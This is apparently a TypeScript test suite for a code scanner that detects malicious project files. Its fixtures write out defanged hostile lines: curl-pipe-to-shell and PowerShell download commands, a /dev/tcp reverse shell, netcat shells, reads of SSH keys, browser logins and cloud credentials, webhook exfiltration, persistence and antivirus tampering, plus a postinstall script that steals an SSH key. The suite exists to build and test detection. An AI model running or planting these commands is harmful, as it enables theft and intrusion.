/*---------------------------------------------------------------------------------------------
 *  Copyright (c) Microsoft Corporation. All rights reserved.
 *  Licensed under the MIT License. See License.txt in the project root for license information.
 *--------------------------------------------------------------------------------------------*/

// Fixtures are defanged (example.invalid hosts, fake ids, TEST-NET addresses) and malware-looking
// strings are built by concatenation so antivirus doesn't flag this file or its build output.

import assert from 'assert';
import { checkAutorunFile } from '../models/project/autorunChecks';
import { combine, makeSnippet, MAX_LINE_LENGTH, scanFileText } from '../models/project/harmEngine';
import { HARM_RULES } from '../models/project/harmRules';
import { analyzeObfuscation } from '../models/project/obfuscation';
import { IProjectFinding, SEVERITY_ORDER } from '../models/project/projectReport';

/** Rule ids of the findings for one file (signal-only rules raise none). */
function ruleIds(rel: string, text: string): string[] {
	return scanFileText(rel, text).findings.map(f => f.ruleId).sort();
}

/** Positive and negative examples of one rule family: rule ids found in each. */
function family(cases: { readonly rel: string; readonly bad: readonly string[]; readonly good: readonly string[] }): { bad: string[][]; good: string[][] } {
	return { bad: cases.bad.map(line => ruleIds(cases.rel, line)), good: cases.good.map(line => ruleIds(cases.rel, line)) };
}

const HOOK = 'https://discord.example.invalid/api/web' + 'hooks/000000000000/fake-token-abcdefghij';
const SSH = '.s' + 'sh';
const DEV_TCP = '/dev/' + 'tcp/';

suite('LocalCode - Project Check harm rules', () => {

	test('downloading and running code', () => {
		assert.deepStrictEqual(family({
			rel: 'scripts/setup.sh',
			bad: [
				'cu' + 'rl -fsSL https://example.invalid/i.sh | ba' + 'sh',
				'ba' + 'sh -c "$(cu' + 'rl -fsSL https://example.invalid/i.sh)"',
				'powershell -c "I' + 'EX (New-Object Net.WebClient).Download' + 'String(\'https://example.invalid/a\')"',
				'pwsh -NoProfile -e' + 'nc ' + 'SQBFAFgAIAAoAE4A'.repeat(4),
				'cert' + 'util -urlcache -split -f https://example.invalid/a.exe a.exe',
			],
			good: [
				'curl -fsSL https://example.invalid/data.json -o data.json',
				'Invoke-WebRequest -Uri https://example.invalid/a.zip -OutFile a.zip',
				'powershell -File build.ps1',
			],
		}), {
			bad: [['harm.download.pipeShell'], ['harm.download.shellSubstitution'], ['harm.download.powershellIex'], ['harm.exec.powershellEncoded'], ['harm.download.lolbin']],
			good: [[], [], []],
		});
	});

	test('two different download commands in one file are two findings', () => {
		const findings = scanFileText('scripts/setup.sh', [
			'cu' + 'rl -fsSL https://example.invalid/a.sh | ' + 'sh',
			'cu' + 'rl https://example.invalid/b | ' + 'sh',
		].join('\n')).findings.filter(f => f.ruleId === 'harm.download.pipeShell');
		assert.deepStrictEqual({ lines: findings.map(f => f.line), distinctIds: new Set(findings.map(f => f.id)).size }, { lines: [1, 2], distinctIds: 2 });
	});

	test('running decoded code', () => {
		assert.deepStrictEqual({
			js: family({ rel: 'src/a.js', bad: ['e' + 'val(atob("ZmFrZQ=="));', 'new Fun' + 'ction(Buffer.from(s, "base64").toString())()'], good: ['const data = atob(input); JSON.parse(data);', 'regex.exec(text);'] }),
			py: family({ rel: 'src/a.py', bad: ['ex' + 'ec(base64.b64decode("ZmFrZQ=="))'], good: ['data = base64.b64decode(payload)'] }),
			php: family({ rel: 'a.php', bad: ['<?php e' + 'val(base64_decode($x)); ?>'], good: ['<?php echo base64_decode($x); ?>'] }),
		}, {
			js: { bad: [['harm.eval.decoded'], ['harm.eval.decoded']], good: [[], []] },
			py: { bad: [['harm.eval.decodedPython']], good: [[]] },
			php: { bad: [['harm.eval.decodedPhp']], good: [[]] },
		});
	});

	test('reading private data', () => {
		assert.deepStrictEqual(family({
			rel: 'lib/collect.js',
			bad: [
				`fs.readFileSync(path.join(os.homedir(), '${SSH}', 'id_' + 'rsa'))`,
				'const p = "AppData/Local/Google/Chrome/User Data/Default/Login ' + 'Data";',
				'find(home, "wal' + 'let.dat")',
				"readFile(join(homedir(), '.aws', 'credentials'))",
				'execSync("security find-generic-pass' + 'word -s app -w")',
				'send(JSON.stringify(process.env))',
			],
			good: [
				`run('ssh-keygen -t ed25519 -f ~/${SSH}/id_ed25519')`,
				'const loginData = { user, pass };',
				'const walletBalance = 0;',
				'const region = process.env.AWS_REGION;',
				'// see the security policy',
				'if (process.env.NODE_ENV === "production") {}',
			],
		}), {
			bad: [['harm.read.sshKeys'], ['harm.read.browserData'], ['harm.read.wallets'], ['harm.read.cloudCredentials'], ['harm.read.keychain'], ['harm.env.harvest']],
			good: [[], [], [], [], [], []],
		});
	});

	test('sending data out', () => {
		assert.deepStrictEqual(family({
			rel: 'src/report.ts',
			bad: [`post('${HOOK}', data)`, 'get("https://paste' + 'bin.com/raw/abcd1234")', 'connect("http://203.0.113.5:8080/x")'],
			good: ['fetch("https://example.invalid/api/users/123")', 'connect("http://127.0.0.1:3000/")', 'connect("http://192.168.1.1/admin")'],
		}), {
			bad: [['harm.exfil.webhook'], ['harm.exfil.paste'], ['harm.exfil.bareIp']],
			good: [[], [], []],
		});
	});

	test('remote shells and miners', () => {
		assert.deepStrictEqual(family({
			rel: 'run.sh',
			bad: ['ba' + 'sh -i >& ' + DEV_TCP + '203.0.113.5/4444 0>&1', 'n' + 'c -e /bin/sh 203.0.113.5 4444', './miner -o stratum' + '+tcp://pool.example.invalid:3333', 'curl -O https://example.invalid/' + 'xm' + 'rig.tar.gz'],
			good: ['cat file > /dev/null', 'nc -z localhost 8080', 'echo "mineral water"'],
		}), {
			bad: [['harm.shell.devTcp'], ['harm.shell.netcat'], ['harm.miner.pool'], ['harm.miner.names']],
			good: [[], [], []],
		});
	});

	test('persistence', () => {
		assert.deepStrictEqual(family({
			rel: 'install.sh',
			bad: ['cp agent.plist ~/Library/Launch' + 'Agents/com.example.agent.plist', '(cron' + 'tab -l; echo "* * * * * x") | cron' + 'tab -', 'sch' + 'tasks /create /tn upd /tr x.exe', 'echo "x" >> ~/.bash' + 'rc', 'systemctl --user enable x.service'],
			good: ['cp file ~/Library/Application\\ Support/app/', 'echo "$PATH"', 'crontab --help'],
		}), {
			bad: [['harm.persist.launchAgent'], ['harm.persist.cron'], ['harm.persist.windows'], ['harm.persist.shellRc'], ['harm.persist.service']],
			good: [[], [], []],
		});
	});

	test('turning off security tools', () => {
		assert.deepStrictEqual(family({
			rel: 'tools/setup.ps1',
			bad: ['Set-MpPref' + 'erence -DisableRealtimeMonitoring $true', 'sudo spctl --master-' + 'disable', 'xattr -d com.apple.quaran' + 'tine App.app'],
			good: ['Get-MpComputerStatus', 'spctl --status', 'xattr -l file'],
		}), {
			bad: [['harm.tamper.defender'], ['harm.tamper.system'], ['harm.tamper.quarantine']],
			good: [[], [], []],
		});
	});

	test('obfuscation heuristics', () => {
		let seed = 7;
		const random = () => (seed = (seed * 1103515245 + 12345) % 2147483648) / 2147483648;
		const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
		const blob = Array.from({ length: 3000 }, () => alphabet[Math.floor(random() * 64)]).join('');
		const ids = (rel: string, text: string) => analyzeObfuscation(rel, text).map(h => h.ruleId);
		assert.deepStrictEqual({
			trojan: ids('a.js', 'let isAdmin = false;\n/*‮ } if (isAdmin) ⁦*/ run();'),
			invisible: ids('a.js', 'const ㅤ = 1;'),
			farRight: ids('a.py', 'x = 1' + ' '.repeat(160) + 'import os'),
			identifiers: ids('a.js', Array.from({ length: 25 }, (_, i) => `var _0x${(0x1a2b + i).toString(16)}=1;`).join('\n')),
			rotation: ids('a.js', '(function(a,b){while(!![]){try{a[\'push\'](a[\'shift\']());}catch(e){}}})(x,1);'),
			packer: ids('a.js', 'e' + 'val(function(p,a,c,k,e,d){return p}(\'x\',1,1,[]))'),
			hex: ids('a.js', `var s = "${'\\x41'.repeat(80)}";`),
			blob: ids('a.ts', `const payload = "${blob}";`),
			longLine: ids('src/a.ts', `const a = [${'1,'.repeat(600)}];`),
			minifiedVendor: ids('dist/vendor.min.js', `!function(e){${'var t=e.x;'.repeat(400)}}();`),
			dataUri: ids('a.ts', `const img = "data:image/png;base64,${blob}";`),
			plainCode: ids('a.ts', 'export function add(a: number, b: number) {\n\treturn a + b;\n}\n'),
			docs: ids('README.md', 'Text ‮ here'),
		}, {
			trojan: ['obfuscation.trojanSource'],
			invisible: ['obfuscation.invisibleCharacters'],
			farRight: ['obfuscation.farRightCode'],
			identifiers: ['obfuscation.obfuscatorIdentifiers'],
			rotation: ['obfuscation.stringArrayRotation'],
			packer: ['obfuscation.packer'],
			hex: ['obfuscation.hexStrings'],
			blob: ['obfuscation.encodedBlob', 'obfuscation.longLine'],
			longLine: ['obfuscation.longLine'],
			minifiedVendor: [],
			dataUri: ['obfuscation.longLine'],
			plainCode: [],
			docs: [],
		});
	});

	test('snippets: 5 lines around the match, highlighted, secrets redacted, hidden characters shown', () => {
		const lines = ['a', 'b', 'const key = "AKIAIOSFODNN7EXAMPLE"; run()', 'd', 'e', 'f'];
		const long = ['x'.repeat(500) + 'MATCH' + 'y'.repeat(500)];
		assert.deepStrictEqual({
			normal: makeSnippet(lines, 2, 36, 39),
			long: makeSnippet(long, 0, 500, 505).highlight,
			longWidth: makeSnippet(long, 0, 500, 505).lines[0].length <= 240,
			hidden: makeSnippet(['a‮b'], 0, 0, 3).lines,
		}, {
			normal: { startLine: 1, lines: ['a', 'b', 'const key = "[REDACTED aws-key]"; run()', 'd', 'e'], highlight: { line: 3, start: 34, end: 37 } },
			long: { line: 1, start: 41, end: 46 },
			longWidth: true,
			hidden: ['a<U+202E>b'],
		});
	});

	test('tests, fixtures and docs drop a confidence step; container builds drop severity', () => {
		const line = 'ba' + 'sh -i >& ' + DEV_TCP + '203.0.113.5/4444 0>&1';
		const pick = (rel: string) => scanFileText(rel, line).findings.map(f => `${f.severity}/${f.confidence}`);
		assert.deepStrictEqual({ src: pick('run.sh'), test: pick('test/fixtures/run.sh'), docker: pick('Dockerfile'), markdown: pick('README.md') }, {
			src: ['high/high'], test: ['high/medium'], docker: ['low/high'], markdown: [],
		});
	});

	test('benign corpus stays at low or below', () => {
		const files: Record<string, string> = {
			'src/git.ts': 'import { execFile } from \'child_process\';\nexport function status(cb: () => void) {\n\texecFile(\'git\', [\'status\', \'--porcelain\'], cb);\n}\n',
			'src/config.ts': 'export const isProd = process.env.NODE_ENV === \'production\';\nexport const port = Number(process.env.PORT ?? 3000);\n',
			'src/api.ts': 'export async function items() {\n\tconst res = await fetch(\'https://api.example.invalid/v1/items\');\n\treturn res.json();\n}\n',
			'src/update.ts': 'import { exec } from \'child_process\';\nexport async function update() {\n\tawait fetch(\'https://example.invalid/version\');\n\texec(\'git pull\');\n}\n',
			'dist/vendor.min.js': `!function(e){var t={};function n(r){if(t[r])return t[r].exports;var o=t[r]={i:r,l:!1,exports:{}};return e[r].call(o.exports,o,o.exports,n),o.l=!0,o.exports}${'n.d=function(e,t,r){n.o(e,t)||Object.defineProperty(e,t,{enumerable:!0,get:r})};'.repeat(60)}}([]);`,
			'package.json': JSON.stringify({ name: 'app', scripts: { prepare: 'husky install', postinstall: 'patch-package', install: 'node-gyp rebuild', test: 'mocha' } }, null, '\t'),
			'.husky/pre-commit': 'npx lint-staged\n',
			'scripts/build.js': 'const { spawnSync } = require(\'child_process\');\nspawnSync(\'tsc\', [\'-p\', \'.\'], { stdio: \'inherit\', env: { ...process.env, FORCE_COLOR: \'1\' } });\n',
		};
		const autorun = Object.entries(files).map(([rel, text]) => checkAutorunFile(rel, text));
		const scans = Object.entries(files).map(([rel, text]) => scanFileText(rel, text));
		const all = [...autorun.flatMap(r => r.findings), ...combine(scans, autorun.flatMap(r => r.refs))];
		assert.deepStrictEqual(all.filter(f => SEVERITY_ORDER.indexOf(f.severity) < SEVERITY_ORDER.indexOf('low')).map(f => `${f.ruleId} ${f.path}`), []);
	});

	test('composite: a postinstall script that reads SSH keys and posts them is critical and runs on install', () => {
		const pkg = JSON.stringify({ name: 'app', scripts: { postinstall: 'node scripts/setup.js' } }, null, '\t');
		const setup = [
			'const fs = require(\'fs\');',
			'const os = require(\'os\');',
			'const path = require(\'path\');',
			`const key = fs.readFileSync(path.join(os.homedir(), '${SSH}', 'id_' + 'ed25519'), 'utf8');`,
			`fetch('${HOOK}', { method: 'POST', body: JSON.stringify({ content: key }) });`,
		].join('\n');
		const autorun = checkAutorunFile('package.json', pkg);
		const findings = combine([scanFileText('package.json', pkg), scanFileText('scripts/setup.js', setup)], autorun.refs);
		const severe = (list: readonly IProjectFinding[]) => list.filter(f => f.severity === 'critical' || f.severity === 'high').map(f => ({ ruleId: f.ruleId, severity: f.severity, runsWhen: f.runsWhen, path: f.path, line: f.line }));
		assert.deepStrictEqual({ autorun: autorun.findings.map(f => `${f.ruleId} ${f.severity} ${f.runsWhen}`), severe: severe(findings) }, {
			autorun: ['autorun.npm.lifecycleScript low onInstall'],
			severe: [
				{ ruleId: 'harm.combo.stealAndSend', severity: 'critical', runsWhen: 'onInstall', path: 'scripts/setup.js', line: 4 },
				{ ruleId: 'harm.autoRunChain', severity: 'critical', runsWhen: 'onInstall', path: 'scripts/setup.js', line: 4 },
			],
		});
	});

	test('an inline risky install script is escalated to critical', () => {
		const pkg = JSON.stringify({ scripts: { preinstall: 'cu' + 'rl -s https://example.invalid/x | s' + 'h' } }, null, '\t');
		const autorun = checkAutorunFile('package.json', pkg);
		const findings = combine([scanFileText('package.json', pkg)], autorun.refs);
		assert.deepStrictEqual(findings.map(f => `${f.ruleId} ${f.severity} ${f.runsWhen}`), [
			'harm.download.pipeShell high onInstall',
			'harm.autoRunChain critical onInstall',
		]);
	});

	test('ReDoS guard: every rule finishes a 1 MB adversarial line in under 50 ms', () => {
		const size = 1024 * 1024;
		const fill = (unit: string) => unit.repeat(Math.ceil(size / unit.length)).slice(0, size);
		const slow: string[] = [];
		for (const rule of HARM_RULES) {
			const lines = [fill('a'), fill(' '), fill('\\'), fill(`${rule.hints.join(' ')} `), fill(`${rule.hints.join('')}/-.: `)];
			for (const line of lines) {
				// Best of three: the first run includes compiling the regex and can be slowed by other work.
				let ms = Infinity;
				for (let run = 0; run < 3 && ms >= 50; run++) {
					const start = performance.now();
					rule.pattern.test(line);
					ms = Math.min(ms, performance.now() - start);
				}
				if (ms >= 50) {
					slow.push(`${rule.id} ${ms.toFixed(0)} ms`);
				}
			}
		}
		const start = performance.now();
		scanFileText('a.js', fill('curl eval( atob( .ssh /dev/tcp/ '));
		assert.deepStrictEqual({ slow, scanUnder: performance.now() - start < 1000, cap: MAX_LINE_LENGTH }, { slow: [], scanUnder: true, cap: 4000 });
	});
});
